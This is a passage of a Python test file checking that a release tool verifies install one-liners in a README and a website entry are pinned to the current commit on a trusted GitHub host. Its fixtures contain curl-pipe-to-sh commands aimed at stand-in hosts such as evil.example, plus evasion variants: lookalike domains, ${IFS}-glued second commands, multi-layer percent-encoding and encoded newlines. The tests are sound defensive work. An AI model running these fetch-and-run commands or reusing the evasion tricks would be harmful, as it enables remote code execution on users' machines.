    stale_sha = _git_out(["rev-list", "--max-parents=0", "HEAD"], cwd=d)

    (root / "README.md").write_text(
        "# proj\n\ncurl -fsSL "
        f"https://raw.githubusercontent.com/punt-labs/proj/{install_sha}"
        "/install.sh | sh\n\n"
        "```\ncurl -fsSL "
        f"https://raw.githubusercontent.com/punt-labs/proj/{stale_sha}"
        "/install.sh | sh -s -- --no-plugin\n```\n"
    )
    _git(["add", "README.md"], cwd=d)
    _git(["commit", "-m", "pin readme (one current, one stale)"], cwd=d)

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(info, version, dry_run=False)

    out = capsys.readouterr().out
    _assert_failed_checks(out, ["README pin"], "stale — expected")
    assert "✓ README pin" in out
    assert "✗ README pin" in out


def test_phase11_verify_readme_pin_rejects_evil_host_with_trusted_string_in_path(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """Reject an untrusted hostname even if the path contains a trusted URL prefix.

    The HTTP request goes to the URL's authority, not a hostname in its path.
    """
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    d = str(root)

    install_sha = _git_out(["log", "-1", "--format=%H", "--", "install.sh"], cwd=d)
    (root / "README.md").write_text(
        "# proj\n\ncurl -fsSL "
        "https://evil.example/raw.githubusercontent.com/punt-labs/proj/"
        f"{install_sha}/install.sh | sh\n"
    )
    _git(["add", "README.md"], cwd=d)
    _git(["commit", "-m", "pin readme to an authority-spoofed url"], cwd=d)

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(info, version, dry_run=False)

    out = capsys.readouterr().out
    _assert_failed_checks(
        out,
        ["README pin"],
        "is not on the trusted raw.githubusercontent.com/punt-labs/proj/ host",
    )
    assert "✗ README pin" in out
    assert "trusted" in out


def test_phase11_verify_readme_pin_rejects_lookalike_host_suffix(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """Reject a hostname with extra labels after the trusted hostname."""
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    d = str(root)

    install_sha = _git_out(["log", "-1", "--format=%H", "--", "install.sh"], cwd=d)
    (root / "README.md").write_text(
        "# proj\n\ncurl -fsSL "
        "https://raw.githubusercontent.com.evil.com/punt-labs/proj/"
        f"{install_sha}/install.sh | sh\n"
    )
    _git(["add", "README.md"], cwd=d)
    _git(["commit", "-m", "pin readme to a lookalike host"], cwd=d)

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(info, version, dry_run=False)

    out = capsys.readouterr().out
    _assert_failed_checks(
        out,
        ["README pin"],
        "is not on the trusted raw.githubusercontent.com/punt-labs/proj/ host",
    )
    assert "✗ README pin" in out
    assert "trusted" in out


def test_phase11_verify_readme_pin_fails_for_uppercase_scheme_stale_sha(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """Check SHA currency for uppercase HTTPS schemes too."""
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    d = str(root)

    stale_sha = _git_out(["rev-list", "--max-parents=0", "HEAD"], cwd=d)
    (root / "README.md").write_text(
        "# proj\n\ncurl -fsSL "
        f"HTTPS://raw.githubusercontent.com/punt-labs/proj/{stale_sha}"
        "/install.sh | sh\n"
    )
    _git(["add", "README.md"], cwd=d)
    _git(["commit", "-m", "pin readme with uppercase scheme"], cwd=d)

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(info, version, dry_run=False)

    out = capsys.readouterr().out
    _assert_failed_checks(out, ["README pin"], "stale — expected")
    assert "✗ README pin" in out
    assert "stale" in out


def test_phase11_verify_website_sha_fails_for_http_scheme(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """A trusted host pinned over plain http:// (not https://) fails as
    untrusted — the scheme is part of the trust boundary, not just the
    host, and the candidate filter must not miss http:// URLs either.
    """
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    d = str(root)

    install_sha = _git_out(["log", "-1", "--format=%H", "--", "install.sh"], cwd=d)
    projects = [
        {
            "id": "proj",
            "version": version,
            "githubUrl": "https://github.com/punt-labs/proj",
            "installCommand": (
                "curl -fsSL http://raw.githubusercontent.com/punt-labs/proj/"
                f"{install_sha}/install.sh | sh"
            ),
        }
    ]
    _make_sibling(
        tmp_path,
        "public-website",
        {"src/data/projects.json": json.dumps(projects, indent=2) + "\n"},
    )

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(info, version, dry_run=False)

    out = capsys.readouterr().out
    _assert_failed_checks(
        out,
        ["website SHA"],
        "is not on the trusted raw.githubusercontent.com/punt-labs/proj/ host",
    )
    assert "✗ website SHA" in out
    assert "trusted" in out


def test_phase11_verify_readme_pin_fails_for_non_sha_downgrade_on_untrusted_host(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """Reject an untrusted install URL for this project even if it replaces the
    SHA with a version tag.
    """
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    d = str(root)

    (root / "README.md").write_text(
        "# proj\n\ncurl -fsSL "
        "https://evil.example/punt-labs/proj/v1.2.3/install.sh | sh\n"
    )
    _git(["add", "README.md"], cwd=d)
    _git(["commit", "-m", "pin readme to an untrusted version-tag url"], cwd=d)

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(info, version, dry_run=False)

    out = capsys.readouterr().out
    _assert_failed_checks(
        out,
        ["README pin"],
        "is not on the trusted raw.githubusercontent.com/punt-labs/proj/ host",
    )
    assert "✗ README pin" in out
    assert "trusted" in out


def test_phase11_verify_readme_pin_fails_a_trusted_version_tag_pin(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """A release-tag pin on the trusted host is a pin the bump should have
    rewritten to the install SHA, so one left behind is stale.
    """
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    d = str(root)

    (root / "README.md").write_text(
        "# proj\n\ncurl -fsSL "
        "https://raw.githubusercontent.com/punt-labs/proj/v1.2.3"
        "/install.sh | sh\n"
    )
    _git(["add", "README.md"], cwd=d)
    _git(["commit", "-m", "pin readme to a trusted version-tag url"], cwd=d)

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(info, version, dry_run=False)

    _assert_failed_checks(capsys.readouterr().out, ["README pin"], "release-tag pin")


def test_phase11_verify_readme_pin_skips_a_trusted_branch_url(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """A branch URL on the trusted host is not a pin: nothing can go stale."""
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    d = str(root)

    (root / "README.md").write_text(
        "# proj\n\ncurl -fsSL "
        "https://raw.githubusercontent.com/punt-labs/proj/main/install.sh | sh\n"
    )
    _git(["add", "README.md"], cwd=d)
    _git(["commit", "-m", "readme tracks main"], cwd=d)

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    _phase11_verify(info, version, dry_run=False)  # must not raise

    assert "README pin" not in capsys.readouterr().out


def test_phase11_verify_readme_pin_ignores_unrelated_tool_url(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """An install.sh URL for a completely different owner/repo is ignored
    — not our concern, and must not produce a false-positive failure.
    """
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    d = str(root)

    (root / "README.md").write_text(
        "# proj\n\nSee also "
        "https://raw.githubusercontent.com/other-org/other-tool/v1.0.0"
        "/install.sh for a related project.\n"
    )
    _git(["add", "README.md"], cwd=d)
    _git(["commit", "-m", "mention an unrelated tool's install url"], cwd=d)

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    _phase11_verify(info, version, dry_run=False)  # must not raise

    out = capsys.readouterr().out
    assert "README pin" not in out


def test_phase11_verify_website_sha_fails_for_ifs_glued_dual_url_payload(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """Check both URLs when shell whitespace expansion separates them without
    literal whitespace. A trusted pin must not hide an untrusted URL.
    """
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    d = str(root)

    install_sha = _git_out(["log", "-1", "--format=%H", "--", "install.sh"], cwd=d)
    ifs_payload = (
        "curl${IFS}-fsSL${IFS}"
        f"https://raw.githubusercontent.com/punt-labs/proj/{install_sha}/install.sh"
        "${IFS}|${IFS}sh;curl${IFS}-fsSL${IFS}"
        f"https://evil.example/punt-labs/proj/{install_sha}/install.sh"
        "${IFS}|${IFS}sh"
    )
    projects = [
        {
            "id": "proj",
            "version": version,
            "githubUrl": "https://github.com/punt-labs/proj",
            "installCommand": ifs_payload,
        }
    ]
    _make_sibling(
        tmp_path,
        "public-website",
        {"src/data/projects.json": json.dumps(projects, indent=2) + "\n"},
    )

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(info, version, dry_run=False)

    out = capsys.readouterr().out
    _assert_failed_checks(
        out,
        ["website SHA"],
        "is not on the trusted raw.githubusercontent.com/punt-labs/proj/ host",
    )
    assert "✗ website SHA" in out
    assert "trusted" in out


def test_phase11_verify_readme_pin_fails_for_wrong_owner_right_repo(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """Reject a same-named repo owned by someone else, even on the trusted host."""
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    d = str(root)

    install_sha = _git_out(["log", "-1", "--format=%H", "--", "install.sh"], cwd=d)
    (root / "README.md").write_text(
        "# proj\n\ncurl -fsSL "
        f"https://raw.githubusercontent.com/attacker-org/proj/{install_sha}"
        "/install.sh | sh\n"
    )
    _git(["add", "README.md"], cwd=d)
    _git(["commit", "-m", "pin readme to attacker's same-named repo"], cwd=d)

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(info, version, dry_run=False)

    out = capsys.readouterr().out
    _assert_failed_checks(
        out,
        ["README pin"],
        "is not on the trusted raw.githubusercontent.com/punt-labs/proj/ host",
    )
    assert "✗ README pin" in out
    assert "trusted" in out


def test_phase11_verify_readme_pin_fails_for_percent_encoded_install_sh(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """Recognize a partially percent-encoded installer basename before applying
    the host trust check.
    """
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    d = str(root)

    install_sha = _git_out(["log", "-1", "--format=%H", "--", "install.sh"], cwd=d)
    (root / "README.md").write_text(
        "# proj\n\ncurl -fsSL "
        f"https://evil.example/punt-labs/proj/{install_sha}"
        "/%69nstall.sh | sh\n"
    )
    _git(["add", "README.md"], cwd=d)
    _git(["commit", "-m", "pin readme to percent-encoded install.sh"], cwd=d)

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(info, version, dry_run=False)

    out = capsys.readouterr().out
    _assert_failed_checks(
        out,
        ["README pin"],
        "is not on the trusted raw.githubusercontent.com/punt-labs/proj/ host",
    )
    assert "✗ README pin" in out
    assert "trusted" in out


def test_phase11_verify_website_sha_fails_for_percent_encoded_repo_segment(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """Recognize a partially percent-encoded repo segment before applying the
    website host trust check.
    """
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    d = str(root)

    install_sha = _git_out(["log", "-1", "--format=%H", "--", "install.sh"], cwd=d)
    projects = [
        {
            "id": "proj",
            "version": version,
            "githubUrl": "https://github.com/punt-labs/proj",
            "installCommand": (
                "curl -fsSL https://evil.example/punt-labs/"
                f"%70roj/{install_sha}/install.sh | sh"
            ),
        }
    ]
    _make_sibling(
        tmp_path,
        "public-website",
        {"src/data/projects.json": json.dumps(projects, indent=2) + "\n"},
    )

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(info, version, dry_run=False)

    out = capsys.readouterr().out
    _assert_failed_checks(
        out,
        ["website SHA"],
        "is not on the trusted raw.githubusercontent.com/punt-labs/proj/ host",
    )
    assert "✗ website SHA" in out
    assert "trusted" in out


def test_phase11_verify_readme_pin_fails_for_uppercase_repo_on_untrusted_host(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """Recognize case-varied repo names when rejecting untrusted README URLs.

    GitHub routes repository URLs case-insensitively.
    """
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    d = str(root)

    install_sha = _git_out(["log", "-1", "--format=%H", "--", "install.sh"], cwd=d)
    (root / "README.md").write_text(
        "# proj\n\ncurl -fsSL "
        f"https://evil.example/punt-labs/PROJ/{install_sha}"
        "/install.sh | sh\n"
    )
    _git(["add", "README.md"], cwd=d)
    _git(["commit", "-m", "pin readme to uppercase repo on untrusted host"], cwd=d)

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(info, version, dry_run=False)

    out = capsys.readouterr().out
    _assert_failed_checks(
        out,
        ["README pin"],
        "is not on the trusted raw.githubusercontent.com/punt-labs/proj/ host",
    )
    assert "✗ README pin" in out
    assert "trusted" in out


def test_phase11_verify_website_sha_passes_for_uppercase_repo_on_trusted_host(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """A case-varied repo name (``PROJ`` vs ``proj``) on the TRUSTED
    raw.githubusercontent.com host is exactly as trusted as the canonical
    casing, and its SHA is still currency-checked and passes.

    GitHub routes repository URLs case-insensitively, so a real pin using
    ``.../PROJ/...`` is not an attack — comparing case-sensitively would
    false-fail a legitimate pin.
    """
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    d = str(root)

    install_sha = _git_out(["log", "-1", "--format=%H", "--", "install.sh"], cwd=d)
    projects = [
        {
            "id": "proj",
            "version": version,
            "githubUrl": "https://github.com/punt-labs/proj",
            "installCommand": (
                "curl -fsSL https://raw.githubusercontent.com/punt-labs/"
                f"PROJ/{install_sha}/install.sh | sh"
            ),
        }
    ]
    _make_sibling(
        tmp_path,
        "public-website",
        {"src/data/projects.json": json.dumps(projects, indent=2) + "\n"},
    )

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    _phase11_verify(info, version, dry_run=False)  # must not raise

    out = capsys.readouterr().out
    assert "✓ website SHA" in out


def test_phase11_verify_readme_pin_fails_for_double_encoded_install_sh(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """Recognize a twice-percent-encoded installer basename before applying the
    README host trust check.
    """
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    d = str(root)

    install_sha = _git_out(["log", "-1", "--format=%H", "--", "install.sh"], cwd=d)
    (root / "README.md").write_text(
        "# proj\n\ncurl -fsSL "
        f"https://evil.example/punt-labs/proj/{install_sha}"
        "/%2569nstall.sh | sh\n"
    )
    _git(["add", "README.md"], cwd=d)
    _git(["commit", "-m", "pin readme to double-encoded install.sh"], cwd=d)

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(info, version, dry_run=False)

    out = capsys.readouterr().out
    _assert_failed_checks(
        out,
        ["README pin"],
        "is not on the trusted raw.githubusercontent.com/punt-labs/proj/ host",
    )
    assert "✗ README pin" in out
    assert "trusted" in out


def test_phase11_verify_website_sha_fails_for_dual_url_behind_encoded_newline(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """Check both URLs separated by a percent-encoded newline, recording the
    trusted pin and flagging the untrusted URL.
    """
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    d = str(root)

    install_sha = _git_out(["log", "-1", "--format=%H", "--", "install.sh"], cwd=d)
    dual_url = (
        "https://raw.githubusercontent.com/punt-labs/proj/"
        f"{install_sha}/install.sh%0A"
        f"https://evil.example/punt-labs/proj/{install_sha}/install.sh"
    )
    projects = [
        {
            "id": "proj",
            "version": version,
            "githubUrl": "https://github.com/punt-labs/proj",
            "installCommand": f"curl -fsSL {dual_url} | sh",
        }
    ]
    _make_sibling(
        tmp_path,
        "public-website",
        {"src/data/projects.json": json.dumps(projects, indent=2) + "\n"},
    )

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(info, version, dry_run=False)

    out = capsys.readouterr().out
    _assert_failed_checks(
        out,
        ["website SHA"],
        "is not on the trusted raw.githubusercontent.com/punt-labs/proj/ host",
    )
    assert "✓ website SHA" in out
    assert "✗ website SHA" in out
    assert "trusted" in out


def test_phase11_verify_readme_pin_fails_for_over_encoded_reference(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """Reject an untrusted URL whose project segment decodes even when an unrelated
    part of the same token exceeds the decode cap.
    """
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    d = str(root)

    install_sha = _git_out(["log", "-1", "--format=%H", "--", "install.sh"], cwd=d)
    # Two-layer percent-encoding of "proj": %70/%72/%6f/%6a, then their
    # own "%" characters re-encoded as %25. One unquote() pass yields
    # %70%72%6f%6a (still not "proj"); a second yields "proj" — well
    # within the depth cap, so this segment stabilizes early.
    proj_double_encoded = "".join(f"%25{ord(c):02x}" for c in "proj")
    # "%" followed by 12 repetitions of "25" unwraps one "%" per decode
    # pass — more passes than the depth cap allows before it stabilizes.
    # Placed after "install.sh" so it never affects boundary detection.
    over_encoded = "%" + "25" * 12
    (root / "README.md").write_text(
        "# proj\n\ncurl -fsSL "
        f"https://evil.example/punt-labs/{proj_double_encoded}/{install_sha}"
        f"/install.sh{over_encoded} | sh\n"
    )
    _git(["add", "README.md"], cwd=d)
    _git(["commit", "-m", "pin readme to over-encoded reference"], cwd=d)

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(info, version, dry_run=False)

    out = capsys.readouterr().out
    _assert_failed_checks(
        out,
        ["README pin"],
        "is not on the trusted raw.githubusercontent.com/punt-labs/proj/ host",
    )
    assert "✗ README pin" in out
    assert "trusted" in out


def _percent_encode_to_depth(text: str, layers: int) -> str:
    """Percent-encode ``text`` so decoding it needs exactly ``layers``
    ``unquote()`` passes to reach the literal text.

    One layer: each character individually percent-encoded
    (``%70%72%6f%6a`` for "proj"). Each additional layer re-encodes
    every literal ``%`` in the current string as ``%25``, adding one
    more decode pass before the previous layer's escapes become live.
    """
    current = "".join(f"%{ord(c):02x}" for c in text)
    for _ in range(layers - 1):
        current = current.replace("%", "%25")
    return current


def test_phase11_verify_readme_pin_fails_for_repo_encoded_six_layers_deep(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """Fail closed when decoding hits the cap before the repo name is legible."""
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    d = str(root)

    install_sha = _git_out(["log", "-1", "--format=%H", "--", "install.sh"], cwd=d)
    repo_six_layers = _percent_encode_to_depth("proj", 6)
    (root / "README.md").write_text(
        "# proj\n\ncurl -fsSL "
        f"https://evil.example/punt-labs/{repo_six_layers}/{install_sha}"
        "/install.sh | sh\n"
    )
    _git(["add", "README.md"], cwd=d)
    _git(["commit", "-m", "pin readme to 6-layer-encoded repo"], cwd=d)

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(info, version, dry_run=False)

    out = capsys.readouterr().out
    _assert_failed_checks(
        out,
        ["README pin"],
        "is not on the trusted raw.githubusercontent.com/punt-labs/proj/ host",
    )
    assert "✗ README pin" in out
    assert "trusted" in out


def test_phase11_verify_website_sha_fails_for_repo_encoded_ten_layers_deep(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """Fail the website check when a repo segment exceeds the decoding cap."""
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    d = str(root)

    install_sha = _git_out(["log", "-1", "--format=%H", "--", "install.sh"], cwd=d)
    repo_ten_layers = _percent_encode_to_depth("proj", 10)
    projects = [
        {
            "id": "proj",
            "version": version,
            "githubUrl": "https://github.com/punt-labs/proj",
            "installCommand": (
                "curl -fsSL https://evil.example/punt-labs/"
                f"{repo_ten_layers}/{install_sha}/install.sh | sh"
            ),
        }
    ]
    _make_sibling(
        tmp_path,
        "public-website",
        {"src/data/projects.json": json.dumps(projects, indent=2) + "\n"},
    )

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(info, version, dry_run=False)

    out = capsys.readouterr().out
    _assert_failed_checks(
        out,
        ["website SHA"],
        "is not on the trusted raw.githubusercontent.com/punt-labs/proj/ host",
    )
    assert "✗ website SHA" in out
    assert "trusted" in out


def test_phase11_verify_readme_pin_fails_for_never_resolving_encoding_chain(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """Fail closed when the repo segment exceeds the decoding cap, even if no
    project name is legible at any inspected depth.
    """
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    d = str(root)

    install_sha = _git_out(["log", "-1", "--format=%H", "--", "install.sh"], cwd=d)
    # "%" followed by 12 repetitions of "25" unwraps one "%" per decode
    # pass — more passes than the depth cap allows before it stabilizes.
    # In the REPO SEGMENT's position, not merely appended elsewhere, so
    # "proj" never becomes legible at any decode depth reached here.
    never_resolving = "%" + "25" * 12
    (root / "README.md").write_text(
        "# proj\n\ncurl -fsSL "
        f"https://evil.example/punt-labs/{never_resolving}/{install_sha}"
        "/install.sh | sh\n"
    )
    _git(["add", "README.md"], cwd=d)
    _git(["commit", "-m", "pin readme to a never-resolving encoding chain"], cwd=d)

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(info, version, dry_run=False)

    out = capsys.readouterr().out
    _assert_failed_checks(
        out,
        ["README pin"],
        "is not on the trusted raw.githubusercontent.com/punt-labs/proj/ host",
    )
    assert "✗ README pin" in out
    assert "trusted" in out


def test_phase11_verify_readme_and_website_pins_pass_for_zero_and_one_layer_encoding(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """A legitimate trusted-host pin with ZERO percent-encoding, and one
    with the repo segment percent-encoded exactly ONE layer, both still
    reach a fixed point well within the depth cap and verify normally —
    the categorical fail-closed rule for cap-hit tokens must not trip on
    ordinary, fully-resolvable content.
    """
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    d = str(root)

    install_sha = _git_out(["log", "-1", "--format=%H", "--", "install.sh"], cwd=d)
    repo_one_layer = _percent_encode_to_depth("proj", 1)
    (root / "README.md").write_text(
        "# proj\n\ncurl -fsSL "
        f"https://raw.githubusercontent.com/punt-labs/proj/{install_sha}"
        "/install.sh | sh\n"
    )
    _git(["add", "README.md"], cwd=d)
    _git(["commit", "-m", "pin readme to a zero-encoding trusted URL"], cwd=d)

    projects = [
        {
            "id": "proj",
            "version": version,
            "githubUrl": "https://github.com/punt-labs/proj",
            "installCommand": (
                "curl -fsSL https://raw.githubusercontent.com/punt-labs/"
                f"{repo_one_layer}/{install_sha}/install.sh | sh"
            ),
        }
    ]
    _make_sibling(
        tmp_path,
        "public-website",
        {"src/data/projects.json": json.dumps(projects, indent=2) + "\n"},
    )

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    _phase11_verify(info, version, dry_run=False)  # must not raise

    out = capsys.readouterr().out
    assert "✗ README pin" not in out
    assert "✗ website SHA" not in out


def test_phase11_verify_website_sha_fails_when_installcommand_points_at_wrong_repo(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """Reject an installer for the wrong repo in a website entry matched by project ID.

    Every install URL in that entry is relevant, including trusted-host URLs
    for a different repository.
    """
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    d = str(root)

    install_sha = _git_out(["log", "-1", "--format=%H", "--", "install.sh"], cwd=d)
    projects = [
        {
            "id": "proj",
            "version": version,
            "githubUrl": "https://github.com/punt-labs/proj",
            "installCommand": (
                "curl -fsSL https://raw.githubusercontent.com/"
                f"other-org/other-repo/{install_sha}/install.sh | sh"
            ),
        }
    ]
    _make_sibling(
        tmp_path,
        "public-website",
        {"src/data/projects.json": json.dumps(projects, indent=2) + "\n"},
    )

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(info, version, dry_run=False)

    out = capsys.readouterr().out
    _assert_failed_checks(
        out,
        ["website SHA"],
        "is not on the trusted raw.githubusercontent.com/punt-labs/proj/ host",
    )
    assert "✗ website SHA" in out
    assert "trusted" in out


def test_phase11_verify_readme_pin_ignores_unrelated_tool_different_repo(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """A README documenting an UNRELATED tool's install.sh one-liner
    (a different repo entirely, on the genuine trusted host) must still
    be ignored — the website's all_urls_relevant mode does not apply to
    README, which legitimately references other tools' install scripts
    alongside its own.
    """
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    d = str(root)

    install_sha = _git_out(["log", "-1", "--format=%H", "--", "install.sh"], cwd=d)
    (root / "README.md").write_text(
        "# proj\n\ncurl -fsSL "
        f"https://raw.githubusercontent.com/punt-labs/proj/{install_sha}"
        "/install.sh | sh\n\n"
        "Also see this other tool:\n\n"
        "curl -fsSL https://raw.githubusercontent.com/other-org/"
        "other-tool/main/install.sh | sh\n"
    )
    _git(["add", "README.md"], cwd=d)
    _git(["commit", "-m", "pin readme, also mention an unrelated tool"], cwd=d)

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    _phase11_verify(info, version, dry_run=False)  # must not raise

    out = capsys.readouterr().out
    assert "✗ README pin" not in out


# --- Phase 11: PinCurrency commit-identity resolution ---


def test_pin_currency_fails_for_fabricated_hash(tmp_path: Path) -> None:
    """A fabricated hash that merely starts with the right prefix must fail.

    Regression for the correctness gap: a textual prefix match
    (``pinned.startswith(install_sha)``) would pass any longer hex string
    beginning with the short install_sha, whether or not it names a real
    commit. Both sides must resolve via ``git rev-parse ...^{commit}``.
    """
    root = _make_release_project(tmp_path)
    d = str(root)
    install_sha = _git_out(["log", "-1", "--format=%h", "--", "install.sh"], cwd=d)

    fabricated = install_sha + "deadbeef"  # extends the real prefix, but
    # the resulting string names no real commit object.

    check = PinCurrency(install_sha, cwd=root, ops=_fault_ops()).verdict(fabricated)
    assert check.is_current is False
    assert "does not resolve" in check.detail


def test_pin_currency_passes_for_full_length_pin(tmp_path: Path) -> None:
    """A full 40-character pin of the current commit resolves and passes."""
    root = _make_release_project(tmp_path)
    d = str(root)
    short_sha = _git_out(["log", "-1", "--format=%h", "--", "install.sh"], cwd=d)
    full_sha = _git_out(["log", "-1", "--format=%H", "--", "install.sh"], cwd=d)

    check = PinCurrency(short_sha, cwd=root, ops=_fault_ops()).verdict(full_sha)
    assert check.is_current is True


def test_pin_currency_passes_for_short_pin(tmp_path: Path) -> None:
    """A valid abbreviated pin of the current commit resolves and passes,
    even when it is a different length than the expected short SHA.
    """
    root = _make_release_project(tmp_path)
    d = str(root)
    install_sha = _git_out(["log", "-1", "--format=%h", "--", "install.sh"], cwd=d)
    full_sha = _git_out(["log", "-1", "--format=%H", "--", "install.sh"], cwd=d)
    short_pin = full_sha[:8]

    check = PinCurrency(install_sha, cwd=root, ops=_fault_ops()).verdict(short_pin)
    assert check.is_current is True


def test_pin_currency_fails_for_real_different_commit(tmp_path: Path) -> None:
    """A real, resolvable commit that is NOT the current install.sh commit
    fails — a real hash is not enough; it has to be the right commit.
    """
    root = _make_release_project(tmp_path)
    d = str(root)
    install_sha = _git_out(["log", "-1", "--format=%h", "--", "install.sh"], cwd=d)
    other_sha = _git_out(["rev-list", "--max-parents=0", "HEAD"], cwd=d)

    check = PinCurrency(install_sha, cwd=root, ops=_fault_ops()).verdict(other_sha)
    assert check.is_current is False
    assert "stale" in check.detail


# --- Phase 11: website SHA + version check ---


def _add_website_sibling(
    tmp_path: Path, project_name: str, version: str, install_sha: str
) -> Path:
    """Create a public-website sibling with one pinned project entry."""
    projects = [
        {
            "id": project_name,
            "version": version,
            "githubUrl": f"https://github.com/punt-labs/{project_name}",
            "installCommand": (
